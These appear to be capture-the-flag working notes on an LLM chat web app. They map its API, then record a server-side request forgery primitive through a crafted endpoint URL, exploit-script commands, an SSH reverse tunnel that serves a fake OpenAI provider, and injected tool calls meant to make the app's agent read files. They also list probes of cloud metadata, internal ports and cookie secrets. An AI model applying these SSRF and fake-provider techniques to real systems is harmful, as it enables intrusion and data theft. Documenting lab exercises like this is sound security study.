# MCP / AnythingYouWantAI Notes

## Target

Allocator:

```bash
curl https://challenges.cncc-2026.xyz/27 -H "Authorization: $CTFD_AUTHORIZATION"
```

Current allocated instance:

```text
http://18.140.212.165:8119
```

An earlier allocator response returned `http://my-assistant-1813e53.cncc-2026.xyz`, but Cloudflare returned `1016 Origin DNS error`.

## App Surface

FastAPI app:

```text
GET  /
GET  /openapi.json
GET  /docs
GET  /redoc
GET  /static/app.js
GET  /api/settings
POST /api/settings
POST /api/settings/test
POST /api/chat
GET  /api/chat/history
DELETE /api/chat/history
```

`/api/settings` stores:

```json
{
  "endpoint_url": "https://openai-compatible.example",
  "model": "gpt-4o",
  "api_key": "optional"
}
```

The backend uses `pydantic-ai/1.94.0` and sends OpenAI-style requests:

```text
GET  <endpoint_url>/models
POST <endpoint_url>/chat/completions
```

Observed chat body:

```json
{"messages":[{"role":"user","content":"hello"}],"model":"gpt-4o","stream":false}
```

If `api_key` is blank/null, the backend sends:

```text
Authorization: Bearer no-key
```

## Confirmed Primitive

`endpoint_url` can contain a query string. The backend appends OpenAI paths into the query, so this keeps the path controllable:

```text
http://172.17.0.1:8119/api/settings?x=
```

Chat then POSTs to the chosen path and leaks non-2xx upstream response bodies:

```json
{"detail":"status_code: 422, model_name: gpt-4o, body: {...}"}
```

Useful command:

```bash
python3 Web/Chall/MCP/Exploit.py --url http://18.140.212.165:8119 --ssrf 'http://172.17.0.1:8119/api/settings?x='
```

## Controlled Provider

A local fake OpenAI server can be exposed with:

```bash
ssh -R 80:127.0.0.1:9001 nokey@localhost.run
```

Then run:

```bash
python3 Web/Chall/MCP/Exploit.py --url http://18.140.212.165:8119 --fake-openai https://YOUR.lhr.life
```

Controlled normal responses are returned by the app.

Controlled `tool_calls` are interpreted by Pydantic AI, but there are no registered tools:

```text
Unknown tool name: 'read_file'. No tools available.
```

The public `/api/chat` response becomes:

```json
{"detail":"Tool 'read_file' exceeded max retries count of 1"}
```

## Dead Ends Checked

- Direct `/mcp`, `/api/mcp`, `/sse`, `/tools/list`: not found.
- Common `/flag`, `/flag.txt`, `/app/flag.txt`, `/api/flag`: not found.
- `127.0.0.1` common ports from SSRF: connection refused.
- Docker bridge scan `172.17.0.1-20` common ports: only `172.17.0.1:8119` responded.
- AWS metadata paths are reachable via `GET` in `/api/settings/test`, but `POST` from `/api/chat` returns 403 and the test endpoint does not expose bodies.
- `file://`, `gopher://`, `ftp://`, `http+unix://` rejected; only `http` and `https` accepted.
- Invalid/tampered `sid` cookies are replaced with fresh signed cookies.
- Small/common `itsdangerous` secrets did not unsign the `sid`.
- Public ports: `22`, `8118`, `8119`, `8120`. `8118` is the same app. `8120` is a TLS `periphery` service requiring an unknown bearer passkey.
